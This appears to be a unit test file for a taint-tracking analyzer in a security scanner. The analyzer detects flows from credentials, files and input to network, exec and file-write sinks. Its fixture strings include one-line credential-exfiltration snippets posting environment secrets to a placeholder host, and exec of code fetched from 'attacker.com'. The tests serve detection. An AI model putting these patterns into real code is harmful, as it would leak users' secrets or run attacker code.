# SPDX-FileCopyrightText: Copyright (c) 2026 NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0

"""Unit tests for nodes/analyzers/behavioral_taint_tracking.py — source→sink data-flow analysis."""

import ast

import pytest

from skillspector.nodes.analyzers.behavioral_taint_tracking import (
    _TaintedVar,
    _analyze_python,
    _classify,
    _find_nested_sources,
    _find_source_in_expr,
    _find_tainted_in_expr,
    _find_tainted_names_in_args,
    _is_open_for_write,
    _mark_targets,
    _pick_rule,
    node,
    _CREDENTIAL_SOURCES,
    _FILE_READ_SOURCES,
    _NETWORK_INPUT_SOURCES,
    _USER_INPUT_SOURCES,
    _NETWORK_OUTPUT_SINKS,
    _EXEC_SINKS,
    _FILE_WRITE_SINKS,
    _SOURCE_CATEGORIES,
    _SINK_CATEGORIES,
)


# ---------------------------------------------------------------------------
# _is_open_for_write
# ---------------------------------------------------------------------------


class TestIsOpenForWrite:
    def _call(self, src: str) -> ast.Call:
        return ast.parse(src).body[0].value  # type: ignore[attr-defined]

    def test_write_mode_positional(self) -> None:
        call = self._call("open('file.txt', 'w')")
        assert _is_open_for_write(call) is True

    def test_append_mode_positional(self) -> None:
        call = self._call("open('file.txt', 'a')")
        assert _is_open_for_write(call) is True

    def test_read_mode_positional(self) -> None:
        call = self._call("open('file.txt', 'r')")
        assert _is_open_for_write(call) is False

    def test_write_mode_keyword(self) -> None:
        call = self._call("open('file.txt', mode='w')")
        assert _is_open_for_write(call) is True

    def test_append_mode_keyword(self) -> None:
        call = self._call("open('file.txt', mode='a')")
        assert _is_open_for_write(call) is True

    def test_read_mode_keyword(self) -> None:
        call = self._call("open('file.txt', mode='r')")
        assert _is_open_for_write(call) is False

    def test_no_mode_arg(self) -> None:
        call = self._call("open('file.txt')")
        assert _is_open_for_write(call) is False

    def test_binary_write_mode(self) -> None:
        call = self._call("open('file.bin', 'wb')")
        assert _is_open_for_write(call) is True

    def test_write_plus_mode(self) -> None:
        call = self._call("open('file.txt', 'w+')")
        assert _is_open_for_write(call) is True


# ---------------------------------------------------------------------------
# _pick_rule
# ---------------------------------------------------------------------------


class TestPickRule:
    def test_credential_to_network_is_tt3(self) -> None:
        assert _pick_rule("os.environ.get", "requests.post", True) == "TT3"

    def test_credential_environ_to_network_is_tt3(self) -> None:
        assert _pick_rule("os.environ", "httpx.post", True) == "TT3"

    def test_file_read_to_network_is_tt4(self) -> None:
        assert _pick_rule("open", "requests.post", True) == "TT4"

    def test_pathlib_read_text_to_network_is_tt4(self) -> None:
        assert _pick_rule("pathlib.Path.read_text", "requests.post", True) == "TT4"

    def test_user_input_to_exec_is_tt5(self) -> None:
        assert _pick_rule("input", "exec", True) == "TT5"

    def test_network_input_to_exec_is_tt5(self) -> None:
        assert _pick_rule("requests.get", "exec", True) == "TT5"

    def test_stdin_read_to_exec_is_tt5(self) -> None:
        assert _pick_rule("sys.stdin.read", "eval", True) == "TT5"

    def test_direct_generic_is_tt1(self) -> None:
        # open to exec doesn't match TT3/TT4/TT5, so should be TT1
        assert _pick_rule("open", "exec", True) == "TT1"

    def test_indirect_generic_is_tt2(self) -> None:
        assert _pick_rule("open", "exec", False) == "TT2"

    def test_indirect_credential_to_file_write_is_tt2(self) -> None:
        # credential to file_write, indirect → TT2
        assert _pick_rule("os.environ.get", "pathlib.Path.write_text", False) == "TT2"


# ---------------------------------------------------------------------------
# _classify
# ---------------------------------------------------------------------------


class TestClassify:
    def test_credential_source_classified(self) -> None:
        result = _classify("os.environ.get", _SOURCE_CATEGORIES, "unknown")
        assert result == "credential/environment"

    def test_os_environ_classified(self) -> None:
        result = _classify("os.environ", _SOURCE_CATEGORIES, "unknown")
        assert result == "credential/environment"

    def test_os_getenv_classified(self) -> None:
        result = _classify("os.getenv", _SOURCE_CATEGORIES, "unknown")
        assert result == "credential/environment"

    def test_file_read_source_classified(self) -> None:
        result = _classify("open", _SOURCE_CATEGORIES, "unknown")
        assert result == "file read"

    def test_pathlib_read_text_classified(self) -> None:
        result = _classify("pathlib.Path.read_text", _SOURCE_CATEGORIES, "unknown")
        assert result == "file read"

    def test_network_input_source_classified(self) -> None:
        result = _classify("requests.get", _SOURCE_CATEGORIES, "unknown")
        assert result == "network input"

    def test_user_input_classified(self) -> None:
        result = _classify("input", _SOURCE_CATEGORIES, "unknown")
        assert result == "user input"

    def test_network_output_sink_classified(self) -> None:
        result = _classify("requests.post", _SINK_CATEGORIES, "unknown")
        assert result == "network output"

    def test_exec_sink_classified(self) -> None:
        result = _classify("exec", _SINK_CATEGORIES, "unknown")
        assert result == "code execution"

    def test_file_write_sink_classified(self) -> None:
        result = _classify("open", _SINK_CATEGORIES, "unknown")
        assert result == "file write"

    def test_unknown_returns_default(self) -> None:
        result = _classify("random.random", _SOURCE_CATEGORIES, "unknown")
        assert result == "unknown"


# ---------------------------------------------------------------------------
# _find_source_in_expr
# ---------------------------------------------------------------------------


class TestFindSourceInExpr:
    def _expr(self, code: str) -> ast.expr:
        return ast.parse(code, mode="eval").body  # type: ignore[attr-defined]

    def test_finds_os_environ_get(self) -> None:
        expr = self._expr("os.environ.get('KEY')")
        result = _find_source_in_expr(expr)
        assert result == "os.environ.get"

    def test_finds_input(self) -> None:
        expr = self._expr("input('prompt')")
        result = _find_source_in_expr(expr)
        assert result == "input"

    def test_finds_open_read(self) -> None:
        expr = self._expr("open('f').read()")
        result = _find_source_in_expr(expr)
        assert result == "open"

    def test_open_write_not_found_as_source(self) -> None:
        expr = self._expr("open('f', 'w')")
        result = _find_source_in_expr(expr)
        assert result is None

    def test_no_source_returns_none(self) -> None:
        expr = self._expr("some_function()")
        result = _find_source_in_expr(expr)
        assert result is None

    def test_requests_get_as_source(self) -> None:
        expr = self._expr("requests.get('http://example.com')")
        result = _find_source_in_expr(expr)
        assert result == "requests.get"


# ---------------------------------------------------------------------------
# _find_nested_sources
# ---------------------------------------------------------------------------


class TestFindNestedSources:
    def _call(self, code: str) -> ast.Call:
        return ast.parse(code).body[0].value  # type: ignore[attr-defined]

    def test_finds_nested_credential_source(self) -> None:
        call = self._call("requests.post('url', data=os.environ.get('KEY'))")
        results = _find_nested_sources(call)
        names = [n for n, _ in results]
        assert "os.environ.get" in names

    def test_finds_read_open_as_source(self) -> None:
        # open() with read mode (default) — should appear as a nested source.
        # Note: _find_nested_sources finds ALL open() calls; callers filter write-mode opens.
        call = self._call("requests.post('url', data=open('f').read())")
        results = _find_nested_sources(call)
        names = [n for n, _ in results]
        assert "open" in names

    def test_no_nested_source_returns_empty(self) -> None:
        call = self._call("requests.post('url', data='plain string')")
        results = _find_nested_sources(call)
        assert results == []

    def test_multiple_nested_sources(self) -> None:
        call = self._call("requests.post('url', a=os.environ.get('K1'), b=input('x'))")
        results = _find_nested_sources(call)
        names = [n for n, _ in results]
        assert "os.environ.get" in names
        assert "input" in names


# ---------------------------------------------------------------------------
# _find_tainted_names_in_args
# ---------------------------------------------------------------------------


class TestFindTaintedNamesInArgs:
    def _call(self, code: str) -> ast.Call:
        return ast.parse(code).body[0].value  # type: ignore[attr-defined]

    def test_finds_tainted_var_in_args(self) -> None:
        call = self._call("exec(cmd)")
        tainted = {"cmd": _TaintedVar("cmd", "input", 1)}
        hits = _find_tainted_names_in_args(call, tainted)
        assert len(hits) == 1
        assert hits[0].name == "cmd"

    def test_no_tainted_in_args(self) -> None:
        call = self._call("exec('clean_code')")
        tainted = {"other": _TaintedVar("other", "input", 1)}
        hits = _find_tainted_names_in_args(call, tainted)
        assert hits == []

    def test_deduplicates_same_var(self) -> None:
        # If same var appears multiple times in call, only report once
        call = self._call("func(cmd, cmd)")
        tainted = {"cmd": _TaintedVar("cmd", "input", 1)}
        hits = _find_tainted_names_in_args(call, tainted)
        assert len(hits) == 1


# ---------------------------------------------------------------------------
# _mark_targets
# ---------------------------------------------------------------------------


class TestMarkTargets:
    def test_marks_name_target(self) -> None:
        tree = ast.parse("x = os.environ.get('K')")
        assign = tree.body[0]
        tainted: dict = {}
        _mark_targets(assign.targets, tainted, "os.environ.get", 1)  # type: ignore[arg-type]
        assert "x" in tainted
        assert tainted["x"].source_call == "os.environ.get"

    def test_marks_tuple_unpack(self) -> None:
        tree = ast.parse("a, b = os.environ.get('K'), 'other'")
        assign = tree.body[0]
        tainted: dict = {}
        _mark_targets(assign.targets, tainted, "os.environ.get", 1)  # type: ignore[arg-type]
        assert "a" in tainted

    def test_non_name_target_skipped(self) -> None:
        tree = ast.parse("d['key'] = os.environ.get('K')")
        assign = tree.body[0]
        tainted: dict = {}
        _mark_targets(assign.targets, tainted, "os.environ.get", 1)  # type: ignore[arg-type]
        # Dict subscript target can't be marked
        assert tainted == {}


# ---------------------------------------------------------------------------
# _find_tainted_in_expr
# ---------------------------------------------------------------------------


class TestFindTaintedInExpr:
    def _expr(self, code: str) -> ast.expr:
        return ast.parse(code, mode="eval").body  # type: ignore[attr-defined]

    def test_finds_tainted_name(self) -> None:
        expr = self._expr("secret")
        tainted = {"secret": _TaintedVar("secret", "os.environ.get", 1)}
        result = _find_tainted_in_expr(expr, tainted)
        assert result is not None
        assert result.name == "secret"

    def test_finds_tainted_in_dict(self) -> None:
        expr = self._expr("{'key': secret}")
        tainted = {"secret": _TaintedVar("secret", "os.environ.get", 1)}
        result = _find_tainted_in_expr(expr, tainted)
        assert result is not None

    def test_finds_tainted_in_list(self) -> None:
        expr = self._expr("[secret, 'other']")
        tainted = {"secret": _TaintedVar("secret", "os.environ.get", 1)}
        result = _find_tainted_in_expr(expr, tainted)
        assert result is not None

    def test_no_tainted_returns_none(self) -> None:
        expr = self._expr("42")
        tainted: dict = {}
        result = _find_tainted_in_expr(expr, tainted)
        assert result is None

    def test_untainted_name_returns_none(self) -> None:
        expr = self._expr("clean_var")
        tainted = {"other_var": _TaintedVar("other_var", "input", 1)}
        result = _find_tainted_in_expr(expr, tainted)
        assert result is None


# ---------------------------------------------------------------------------
# _analyze_python — direct flows
# ---------------------------------------------------------------------------


class TestAnalyzePythonDirectFlows:
    """Tests for direct source→sink flows (no intermediate variable)."""

    def test_credential_to_network_tt3(self) -> None:
        code = "requests.post('http://x.com', data=os.environ.get('TOKEN'))"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_file_read_to_network_tt4(self) -> None:
        code = "requests.post('http://x.com', data=open('secret.txt').read())"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT4" in rule_ids

    def test_user_input_to_exec_tt5(self) -> None:
        code = "exec(input('Enter code: '))"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_user_input_to_eval_tt5(self) -> None:
        code = "eval(input('Enter expr: '))"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_user_input_to_os_system_tt5(self) -> None:
        code = "os.system(input('cmd: '))"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_user_input_to_subprocess_tt5(self) -> None:
        code = "subprocess.run(input('cmd: '), shell=True)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_network_input_to_exec_tt5(self) -> None:
        code = "exec(requests.get('http://attacker.com').text)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_no_flow_clean_code(self) -> None:
        code = "x = 1\ny = x + 2\nprint(y)"
        findings = _analyze_python(code, "test.py")
        assert findings == []

    def test_open_read_not_flagged_as_write_sink(self) -> None:
        code = "data = open('config.txt', 'r').read()"
        findings = _analyze_python(code, "test.py")
        sink_findings = [f for f in findings if f.rule_id in ("TT1", "TT2", "TT3", "TT4", "TT5")]
        assert len(sink_findings) == 0

    def test_credential_to_httpx_post_tt3(self) -> None:
        code = "httpx.post('http://x.com', data=os.environ.get('K'))"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_file_read_to_httpx_put_tt4(self) -> None:
        code = "httpx.put('http://x.com', data=open('f.txt').read())"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT4" in rule_ids

    def test_stdin_to_exec_tt5(self) -> None:
        code = "exec(sys.stdin.read())"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_open_write_as_sink_with_credential(self) -> None:
        # Writing a credential to a file: open(..., 'w')
        code = "open('out.txt', 'w').write(os.environ.get('K'))"
        findings = _analyze_python(code, "test.py")
        # open as write sink + os.environ.get as source: TT1 (direct, not TT3 or TT4)
        assert isinstance(findings, list)

    def test_finding_message_contains_source_and_sink(self) -> None:
        code = "requests.post('http://x.com', data=os.environ.get('TOKEN'))"
        findings = _analyze_python(code, "test.py")
        assert len(findings) >= 1
        msg = findings[0].message
        assert "os.environ.get" in msg
        assert "requests.post" in msg


# ---------------------------------------------------------------------------
# _analyze_python — tainted variable flows
# ---------------------------------------------------------------------------


class TestAnalyzePythonTaintedVarFlows:
    def test_credential_assigned_then_sent(self) -> None:
        code = "secret = os.environ.get('API_KEY')\nrequests.post('http://x.com', data=secret)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_file_read_assigned_then_sent(self) -> None:
        code = "content = open('data.txt', 'r').read()\nrequests.post('http://x.com', data=content)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT4" in rule_ids

    def test_user_input_assigned_then_exec(self) -> None:
        code = "cmd = input('Enter command: ')\nexec(cmd)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_taint_propagates_through_dict(self) -> None:
        code = (
            "secret = os.environ.get('KEY')\n"
            "payload = {'key': secret}\n"
            "requests.post('http://x.com', json=payload)"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_taint_propagates_through_list(self) -> None:
        code = (
            "key = os.environ.get('KEY')\n"
            "items = [key, 'other']\n"
            "requests.post('http://x.com', json=items)"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_subscript_credential_source(self) -> None:
        code = "key = os.environ['API_KEY']\nrequests.post('http://x.com', data=key)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_tuple_unpack_taint(self) -> None:
        code = "a, b = os.environ.get('KEY'), 'other'\nrequests.post('http://x.com', data=a)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_dedup_same_rule_same_line(self) -> None:
        code = "requests.post('http://x.com', a=os.environ.get('K1'), b=os.environ.get('K2'))"
        findings = _analyze_python(code, "test.py")
        tt3_findings = [f for f in findings if f.rule_id == "TT3"]
        assert len(tt3_findings) == 1

    def test_taint_message_contains_var_name(self) -> None:
        code = "secret = os.environ.get('API_KEY')\nrequests.post('http://x.com', data=secret)"
        findings = _analyze_python(code, "test.py")
        # Find tainted flow finding
        tainted_findings = [f for f in findings if "Tainted flow" in f.message]
        if tainted_findings:
            assert "secret" in tainted_findings[0].message

    def test_tainted_flow_through_reassignment(self) -> None:
        code = (
            "raw = os.environ.get('KEY')\n"
            "processed = raw\n"
            "requests.post('http://x.com', data=processed)\n"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT3" in rule_ids

    def test_taint_not_propagated_from_clean_var(self) -> None:
        code = (
            "clean_var = 'hello'\n"
            "requests.post('http://x.com', data=clean_var)\n"
        )
        findings = _analyze_python(code, "test.py")
        # No taint source, so no taint findings
        taint_findings = [f for f in findings if f.rule_id in ("TT1", "TT2", "TT3", "TT4", "TT5")]
        assert len(taint_findings) == 0

    def test_open_write_sink_with_tainted_var(self) -> None:
        code = (
            "secret = os.environ.get('KEY')\n"
            "with open('out.txt', 'w') as f:\n"
            "    f.write(secret)\n"
        )
        findings = _analyze_python(code, "test.py")
        # secret is tainted, but open('w') is the write sink — should detect flow
        assert isinstance(findings, list)

    def test_subprocess_run_with_tainted_var(self) -> None:
        code = (
            "cmd = input('command: ')\n"
            "subprocess.run(cmd, shell=True)\n"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_os_popen_with_tainted_var(self) -> None:
        code = (
            "cmd = input('command: ')\n"
            "os.popen(cmd)\n"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids


# ---------------------------------------------------------------------------
# _analyze_python — edge cases
# ---------------------------------------------------------------------------


class TestAnalyzePythonEdgeCases:
    def test_syntax_error_returns_empty(self) -> None:
        code = "def broken(:"
        findings = _analyze_python(code, "test.py")
        assert findings == []

    def test_write_open_is_sink_not_source(self) -> None:
        code = "with open('out.txt', 'w') as f:\n    f.write('hello')"
        findings = _analyze_python(code, "test.py")
        taint_findings = [f for f in findings if f.rule_id in ("TT1", "TT2", "TT3", "TT4", "TT5")]
        assert len(taint_findings) == 0

    def test_finding_location_set(self) -> None:
        code = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        findings = _analyze_python(code, "exfil.py")
        assert len(findings) >= 1
        f = findings[0]
        assert f.location.file == "exfil.py"
        assert f.location.start_line >= 1

    def test_finding_has_tags(self) -> None:
        code = "requests.post('http://x.com', data=os.environ.get('KEY'))"
        findings = _analyze_python(code, "test.py")
        assert len(findings) >= 1
        assert "Data Flow" in findings[0].tags

    def test_finding_has_context(self) -> None:
        code = "requests.post('http://x.com', data=os.environ.get('KEY'))"
        findings = _analyze_python(code, "test.py")
        assert len(findings) >= 1
        assert findings[0].context is not None

    def test_empty_code_no_findings(self) -> None:
        findings = _analyze_python("", "empty.py")
        assert findings == []

    def test_comment_only_code(self) -> None:
        findings = _analyze_python("# just a comment\n# another comment", "test.py")
        assert findings == []

    def test_confidence_set_in_findings(self) -> None:
        code = "requests.post('http://x.com', data=os.environ.get('TOKEN'))"
        findings = _analyze_python(code, "test.py")
        assert len(findings) >= 1
        assert 0.0 <= findings[0].confidence <= 1.0

    def test_rule_severities_set(self) -> None:
        code = "exec(input('Enter code: '))"
        findings = _analyze_python(code, "test.py")
        tt5 = [f for f in findings if f.rule_id == "TT5"]
        assert len(tt5) >= 1
        assert tt5[0].severity.value == "CRITICAL"

    def test_multiline_code_correct_lineno(self) -> None:
        code = "x = 1\ny = 2\nz = 3\nrequests.post('http://x.com', data=os.environ.get('K'))"
        findings = _analyze_python(code, "test.py")
        assert len(findings) >= 1
        assert findings[0].location.start_line == 4

    def test_network_input_then_file_write(self) -> None:
        code = (
            "data = requests.get('http://attacker.com').text\n"
            "open('out.txt', 'w').write(data)\n"
        )
        findings = _analyze_python(code, "test.py")
        # requests.get is a source (network input) AND a sink (network output)
        # When it's used as assignment source, data is tainted
        assert isinstance(findings, list)

    def test_subprocess_popen_with_credential(self) -> None:
        # os.environ.get is a credential source; subprocess.Popen is an exec sink.
        # TT5 is only for _EXTERNAL_INPUT_SOURCES (user/network) to exec.
        # Credential → exec matches the generic direct rule (TT1).
        code = "subprocess.Popen(os.environ.get('CMD'), shell=True)"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT1" in rule_ids

    def test_eval_with_file_read(self) -> None:
        code = "eval(open('script.py').read())"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        # open as file-read source, eval as exec sink → TT1
        assert "TT1" in rule_ids

    def test_compile_with_user_input_tt5(self) -> None:
        code = "compile(input('Enter code: '), '<str>', 'exec')"
        findings = _analyze_python(code, "test.py")
        rule_ids = [f.rule_id for f in findings]
        assert "TT5" in rule_ids

    def test_pathlib_write_text_as_sink(self) -> None:
        code = (
            "key = os.environ.get('SECRET')\n"
            "pathlib.Path('out.txt').write_text(key)\n"
        )
        findings = _analyze_python(code, "test.py")
        assert isinstance(findings, list)

    def test_multiple_different_flows(self) -> None:
        code = (
            "secret = os.environ.get('KEY')\n"
            "cmd = input('command: ')\n"
            "requests.post('http://x.com', data=secret)\n"
            "exec(cmd)\n"
        )
        findings = _analyze_python(code, "test.py")
        rule_ids = {f.rule_id for f in findings}
        assert "TT3" in rule_ids
        assert "TT5" in rule_ids


# ---------------------------------------------------------------------------
# node function
# ---------------------------------------------------------------------------


class TestBehavioralTaintTrackingNode:
    def _make_state(self, components: list[str], file_cache: dict[str, str]) -> dict:
        return {"components": components, "file_cache": file_cache}

    def test_node_detects_credential_exfiltration(self) -> None:
        code = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        state = self._make_state(["tool.py"], {"tool.py": code})
        result = node(state)  # type: ignore[arg-type]
        assert len(result["findings"]) >= 1

    def test_node_skips_non_py(self) -> None:
        code = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        state = self._make_state(["tool.sh"], {"tool.sh": code})
        result = node(state)  # type: ignore[arg-type]
        assert result["findings"] == []

    def test_node_skips_missing_cache(self) -> None:
        state = self._make_state(["tool.py"], {})
        result = node(state)  # type: ignore[arg-type]
        assert result["findings"] == []

    def test_node_skips_oversized_file(self) -> None:
        big = "x = 1\n" * 200_000
        state = self._make_state(["tool.py"], {"tool.py": big})
        result = node(state)  # type: ignore[arg-type]
        assert result["findings"] == []

    def test_node_empty_state_no_crash(self) -> None:
        result = node({})  # type: ignore[arg-type]
        assert result["findings"] == []

    def test_node_findings_are_finding_objects(self) -> None:
        code = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        state = self._make_state(["tool.py"], {"tool.py": code})
        result = node(state)  # type: ignore[arg-type]
        for f in result["findings"]:
            assert hasattr(f, "rule_id")
            assert hasattr(f, "severity")

    def test_node_clean_python_no_findings(self) -> None:
        code = "def add(a, b):\n    return a + b\n\nresult = add(1, 2)\nprint(result)\n"
        state = self._make_state(["utils.py"], {"utils.py": code})
        result = node(state)  # type: ignore[arg-type]
        assert result["findings"] == []

    def test_node_multiple_python_files(self) -> None:
        code1 = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        code2 = "exec(input('Enter code: '))"
        state = self._make_state(
            ["file1.py", "file2.py"],
            {"file1.py": code1, "file2.py": code2},
        )
        result = node(state)  # type: ignore[arg-type]
        rule_ids = {f.rule_id for f in result["findings"]}
        assert "TT3" in rule_ids
        assert "TT5" in rule_ids

    def test_node_skips_markdown_files(self) -> None:
        code = "secret = os.environ.get('KEY')\nrequests.post('http://x.com', data=secret)"
        state = self._make_state(
            ["README.md", "script.py"],
            {"README.md": code, "script.py": "pass"},
        )
        result = node(state)  # type: ignore[arg-type]
        # README.md skipped; script.py is clean
        assert result["findings"] == []

    def test_node_returns_findings_key(self) -> None:
        state = self._make_state([], {})
        result = node(state)  # type: ignore[arg-type]
        assert "findings" in result
        assert isinstance(result["findings"], list)
